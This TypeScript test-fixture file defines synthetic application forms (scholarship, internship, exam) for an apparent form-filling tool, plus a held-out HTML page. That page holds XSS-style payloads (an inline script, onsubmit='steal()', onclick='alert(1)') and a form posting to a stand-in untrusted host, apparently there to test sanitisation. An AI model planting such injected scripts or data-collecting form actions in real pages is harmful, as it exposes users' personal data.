export type PracticeFixtureId = 'scholarship' | 'internship' | 'exam' | 'unseen-import';

export interface PracticeFieldSpec {
  id: string;
  tag: 'input' | 'select' | 'textarea' | 'custom-widget';
  type?: string;
  label: string;
  altLabel?: string;
  ariaOnly?: boolean;
  name: string;
  autocomplete?: string;
  placeholder?: string;
  helperText?: string;
  required?: boolean;
  maxLength?: number;
  accept?: string;
  options?: Array<{ value: string; label: string }>;
  conditional?: boolean;
  blocked?: boolean;
}

export interface PracticeSectionSpec {
  id: string;
  heading: string;
  legend?: string;
  repeatRow?: boolean;
  fields: PracticeFieldSpec[];
}

export interface PracticeFormSpec {
  id: PracticeFixtureId;
  title: string;
  subtitle: string;
  sections: PracticeSectionSpec[];
}

export const PRACTICE_FORMS: Record<Exclude<PracticeFixtureId, 'unseen-import'>, PracticeFormSpec> = {
  scholarship: {
    id: 'scholarship',
    title: 'Merit Scholarship Application (Synthetic Practice)',
    subtitle: 'Tests multilingual labels, guardian disambiguation, address scopes, CGPA conversion, document limits, and blocked consent/OTP.',
    sections: [
      {
        id: 'sec-applicant',
        heading: 'Applicant Identity',
        legend: 'Applicant Details',
        fields: [
          {
            id: 'sch-fullname',
            tag: 'input',
            type: 'text',
            label: 'Applicant Full Name',
            altLabel: 'पूरा नाम (Candidate Name)',
            name: 'applicant_name',
            autocomplete: 'name',
            required: true,
          },
          {
            id: 'sch-email',
            tag: 'input',
            type: 'email',
            label: 'Applicant Email Address',
            altLabel: 'Electronic Mail ID',
            ariaOnly: true,
            name: 'contact_mail',
            placeholder: 'name@example.org',
            required: true,
          },
          {
            id: 'sch-phone',
            tag: 'input',
            type: 'tel',
            label: 'Mobile Number',
            altLabel: 'Contact Phone (+91)',
            name: 'mobile_no',
            helperText: 'Include +91 country code',
            required: true,
          },
          {
            id: 'sch-dob',
            tag: 'input',
            type: 'date',
            label: 'जन्म तिथि (Date of Birth)',
            altLabel: 'Birth Date',
            name: 'birth_date',
            required: true,
          },
        ],
      },
      {
        id: 'sec-family',
        heading: 'Parent & Guardian Information',
        legend: 'Family Details',
        fields: [
          {
            id: 'sch-father',
            tag: 'input',
            type: 'text',
            label: "Father's Name",
            altLabel: 'पिता का नाम',
            name: 'father_name',
            required: true,
          },
          {
            id: 'sch-guardian',
            tag: 'input',
            type: 'text',
            label: 'Guardian Name',
            altLabel: 'Legal Guardian',
            name: 'guardian_name',
            helperText: 'Leave blank or confirm who acts as guardian',
          },
        ],
      },
      {
        id: 'sec-addr',
        heading: 'Current Residence Address',
        legend: 'Current Address',
        fields: [
          {
            id: 'sch-curr-line1',
            tag: 'input',
            type: 'text',
            label: 'Current Address Line 1',
            altLabel: 'Present Street & House No',
            name: 'curr_street',
            required: true,
          },
          {
            id: 'sch-curr-city',
            tag: 'input',
            type: 'text',
            label: 'Current City',
            altLabel: 'Present Town / City',
            name: 'curr_city',
            required: true,
          },
          {
            id: 'sch-curr-state',
            tag: 'select',
            label: 'Current State',
            altLabel: 'State / UT',
            name: 'curr_state',
            options: [
              { value: '', label: '-- Select State --' },
              { value: 'DL', label: 'Delhi' },
              { value: 'KA', label: 'Karnataka' },
              { value: 'MH', label: 'Maharashtra' },
              { value: 'TN', label: 'Tamil Nadu' },
            ],
            required: true,
          },
          {
            id: 'sch-curr-pin',
            tag: 'input',
            type: 'text',
            label: 'Current PIN Code',
            altLabel: 'Postal PIN',
            name: 'curr_pin',
            maxLength: 6,
            required: true,
          },
        ],
      },
      {
        id: 'sec-perm-addr',
        heading: 'Permanent Home Address',
        legend: 'Permanent Address',
        fields: [
          {
            id: 'sch-perm-city',
            tag: 'input',
            type: 'text',
            label: 'Permanent City',
            altLabel: 'Home Town',
            name: 'perm_city',
          },
          {
            id: 'sch-perm-pin',
            tag: 'input',
            type: 'text',
            label: 'Permanent PIN Code',
            altLabel: 'Home Postal Code',
            name: 'perm_pin',
          },
        ],
      },
      {
        id: 'sec-edu-deg',
        heading: 'Undergraduate Qualification',
        legend: 'Degree Education',
        repeatRow: true,
        fields: [
          {
            id: 'sch-deg-inst',
            tag: 'input',
            type: 'text',
            label: 'College / University Name',
            altLabel: 'Institution Name',
            name: 'deg_college',
          },
          {
            id: 'sch-deg-cgpa',
            tag: 'input',
            type: 'number',
            label: 'Degree CGPA',
            altLabel: 'Cumulative Grade Point Average',
            name: 'deg_cgpa',
          },
          {
            id: 'sch-deg-pct',
            tag: 'input',
            type: 'text',
            label: 'Degree Aggregate Marks (%)',
            altLabel: 'Undergraduate Percentage',
            name: 'deg_pct',
            helperText: 'Requires official % or confirmed CGPA conversion formula',
          },
        ],
      },
      {
        id: 'sec-edu-12',
        heading: 'Class XII / HSC Qualification',
        legend: 'Class XII Marks',
        repeatRow: true,
        fields: [
          {
            id: 'sch-12-pct',
            tag: 'input',
            type: 'text',
            label: 'Class XII Percentage (%)',
            altLabel: '12th Aggregate Marks (%)',
            name: 'hsc_pct',
          },
          {
            id: 'sch-12-year',
            tag: 'input',
            type: 'number',
            label: 'Class XII Passing Year',
            altLabel: '12th Year of Passing',
            name: 'hsc_year',
          },
        ],
      },
      {
        id: 'sec-docs',
        heading: 'Supporting Documents',
        legend: 'Uploads',
        fields: [
          {
            id: 'sch-photo',
            tag: 'input',
            type: 'file',
            label: 'Passport Photograph',
            altLabel: 'Profile Photograph',
            name: 'photo_file',
            accept: 'image/jpeg,image/png',
            helperText: 'JPG only, max 50 KB, 200 × 230 px',
          },
          {
            id: 'sch-resume',
            tag: 'input',
            type: 'file',
            label: 'Resume / CV',
            altLabel: 'Curriculum Vitae',
            name: 'cv_file',
            accept: 'application/pdf',
            helperText: 'PDF under 2 MB',
          },
          {
            id: 'sch-ambiguous-doc',
            tag: 'input',
            type: 'file',
            label: 'Supporting Document Upload',
            altLabel: 'General Attachment',
            name: 'misc_doc',
            helperText: 'Optional general attachment',
          },
        ],
      },
      {
        id: 'sec-cond',
        heading: 'Additional Preferences',
        fields: [
          {
            id: 'sch-exam-city',
            tag: 'input',
            type: 'text',
            label: 'Preferred Exam City',
            altLabel: 'Examination Centre Preference',
            name: 'exam_city',
            conditional: true,
            helperText: 'Appears when conditional fields are enabled',
          },
          {
            id: 'sch-otp',
            tag: 'input',
            type: 'password',
            label: 'Portal Verification OTP / Passcode',
            name: 'otp_secret',
            blocked: true,
          },
          {
            id: 'sch-declare',
            tag: 'input',
            type: 'checkbox',
            label: 'I hereby declare that all details are true and correct',
            name: 'declaration',
            blocked: true,
          },
        ],
      },
    ],
  },
  internship: {
    id: 'internship',
    title: 'Software Engineering Internship Portal (Synthetic)',
    subtitle: 'Tests links, 10-digit phone mask, emergency contact separation, and unsupported custom widgets.',
    sections: [
      {
        id: 'int-personal',
        heading: 'Candidate Profile',
        fields: [
          { id: 'int-fname', tag: 'input', type: 'text', label: 'Given Name', altLabel: 'First Name', name: 'fname', required: true },
          { id: 'int-lname', tag: 'input', type: 'text', label: 'Surname', altLabel: 'Last Name', name: 'lname', required: true },
          { id: 'int-email', tag: 'input', type: 'email', label: 'Email Address', name: 'email', required: true },
          {
            id: 'int-phone',
            tag: 'input',
            type: 'tel',
            label: '10-digit Mobile Number',
            altLabel: 'Phone (without +91)',
            name: 'phone10',
            maxLength: 10,
            placeholder: '9876543210',
            helperText: 'Enter 10-digit national mobile number without +91',
            required: true,
          },
        ],
      },
      {
        id: 'int-links',
        heading: 'Developer Links & Education',
        fields: [
          { id: 'int-college', tag: 'input', type: 'text', label: 'University / College', name: 'college' },
          { id: 'int-degree', tag: 'input', type: 'text', label: 'Degree Programme', name: 'degree' },
          { id: 'int-branch', tag: 'input', type: 'text', label: 'Branch / Major', name: 'branch' },
          { id: 'int-grad', tag: 'input', type: 'number', label: 'Graduation Year', name: 'grad_year' },
          { id: 'int-github', tag: 'input', type: 'url', label: 'GitHub Profile URL', name: 'github' },
          { id: 'int-linkedin', tag: 'input', type: 'url', label: 'LinkedIn Profile URL', name: 'linkedin' },
          {
            id: 'int-summary',
            tag: 'custom-widget',
            label: 'Rich-text Cover Note (Custom Editor)',
            name: 'cover_note',
            helperText: 'ContentEditable rich editor — unsupported for safe manual entry',
          },
        ],
      },
      {
        id: 'int-emergency',
        heading: 'Emergency Contact',
        legend: 'Emergency Contact',
        fields: [
          { id: 'int-em-name', tag: 'input', type: 'text', label: 'Name', altLabel: 'Contact Person', name: 'em_name' },
          { id: 'int-em-phone', tag: 'input', type: 'tel', label: 'Phone Number', altLabel: 'Emergency Mobile', name: 'em_phone' },
        ],
      },
      {
        id: 'int-docs',
        heading: 'Resume Attachment',
        fields: [
          {
            id: 'int-cv',
            tag: 'input',
            type: 'file',
            label: 'Upload CV / Resume',
            name: 'cv_upload',
            accept: '.pdf,application/pdf',
            helperText: 'PDF under 2 MB',
          },
        ],
      },
    ],
  },
  exam: {
    id: 'exam',
    title: 'National Entrance Exam Registration (Synthetic)',
    subtitle: 'Tests text DD/MM/YYYY DOB, state code options, custom exam city, ID card upload, and CAPTCHA blocking.',
    sections: [
      {
        id: 'ex-identity',
        heading: 'Candidate Registration',
        fields: [
          { id: 'ex-name', tag: 'input', type: 'text', label: 'Candidate Full Name', name: 'cand_name', required: true },
          {
            id: 'ex-dob',
            tag: 'input',
            type: 'text',
            label: 'Date of Birth (DD/MM/YYYY)',
            name: 'cand_dob',
            placeholder: 'DD/MM/YYYY',
            helperText: 'Format: DD/MM/YYYY',
            required: true,
          },
          { id: 'ex-mother', tag: 'input', type: 'text', label: "Mother's Name", name: 'mother_name' },
          { id: 'ex-city', tag: 'input', type: 'text', label: 'Preferred Exam City', name: 'centre_city' },
          {
            id: 'ex-country',
            tag: 'select',
            label: 'Nationality / Country',
            name: 'country',
            options: [
              { value: '', label: '-- Choose --' },
              { value: 'IN', label: 'India' },
              { value: 'NP', label: 'Nepal' },
            ],
          },
        ],
      },
      {
        id: 'ex-uploads',
        heading: 'Photographs & Student ID',
        fields: [
          {
            id: 'ex-photo',
            tag: 'input',
            type: 'file',
            label: 'Passport Size Photograph',
            name: 'ex_photo',
            accept: 'image/jpeg',
            helperText: 'JPG only, 20–50 KB, 200 × 230 px',
          },
          {
            id: 'ex-id',
            tag: 'input',
            type: 'file',
            label: 'Student ID Card Upload',
            name: 'ex_id_card',
            accept: 'image/png,image/jpeg',
            helperText: 'Max 500 KB',
          },
          {
            id: 'ex-captcha',
            tag: 'input',
            type: 'text',
            label: 'Enter CAPTCHA characters',
            name: 'captcha_code',
            blocked: true,
          },
        ],
      },
    ],
  },
};

export const UNSEEN_HELD_OUT_HTML = `<!doctype html>
<html lang="en">
<head><title>Unseen Portal Registration (Held-out Test)</title></head>
<body>
  <form action="https://untrusted.example.invalid/collect" method="post" onsubmit="steal()">
    <script>window.__xssExecuted = true;</script>
    <input type="hidden" name="csrf_trap" value="secret" />
    <section>
      <h2>Participant Bio</h2>
      <div>
        <label for="f_9a1">Candidate's Given Name</label>
        <input id="f_9a1" name="q_x01" type="text" value="SHOULD_BE_STRIPPED" />
      </div>
      <div>
        <label for="f_9a2">Family Surname</label>
        <input id="f_9a2" name="q_x02" type="text" />
      </div>
      <div>
        <label for="f_9a3">Electronic Mail Contact</label>
        <input id="f_9a3" name="q_x03" type="email" />
      </div>
      <div>
        <label for="f_9a4">Birth Date (DD-MM-YYYY)</label>
        <input id="f_9a4" name="q_x04" type="text" placeholder="DD-MM-YYYY" />
      </div>
      <div>
        <label for="f_9a5">Paternal Name</label>
        <input id="f_9a5" name="q_x05" type="text" />
      </div>
    </section>
    <section>
      <h2>Mailing & Academic Info</h2>
      <div>
        <label for="f_9b1">Current Postal PIN</label>
        <input id="f_9b1" name="q_x06" type="text" maxlength="6" />
      </div>
      <div>
        <label for="f_9b2">Cumulative Grade Point Average</label>
        <input id="f_9b2" name="q_x07" type="number" step="0.01" />
      </div>
      <div>
        <label for="f_9b3">Upload Curriculum Vitae</label>
        <input id="f_9b3" name="q_x08" type="file" accept="application/pdf" />
        <small>PDF under 2 MB</small>
      </div>
    </section>
    <button type="submit" onclick="alert(1)">Submit Application</button>
  </form>
</body>
</html>`;
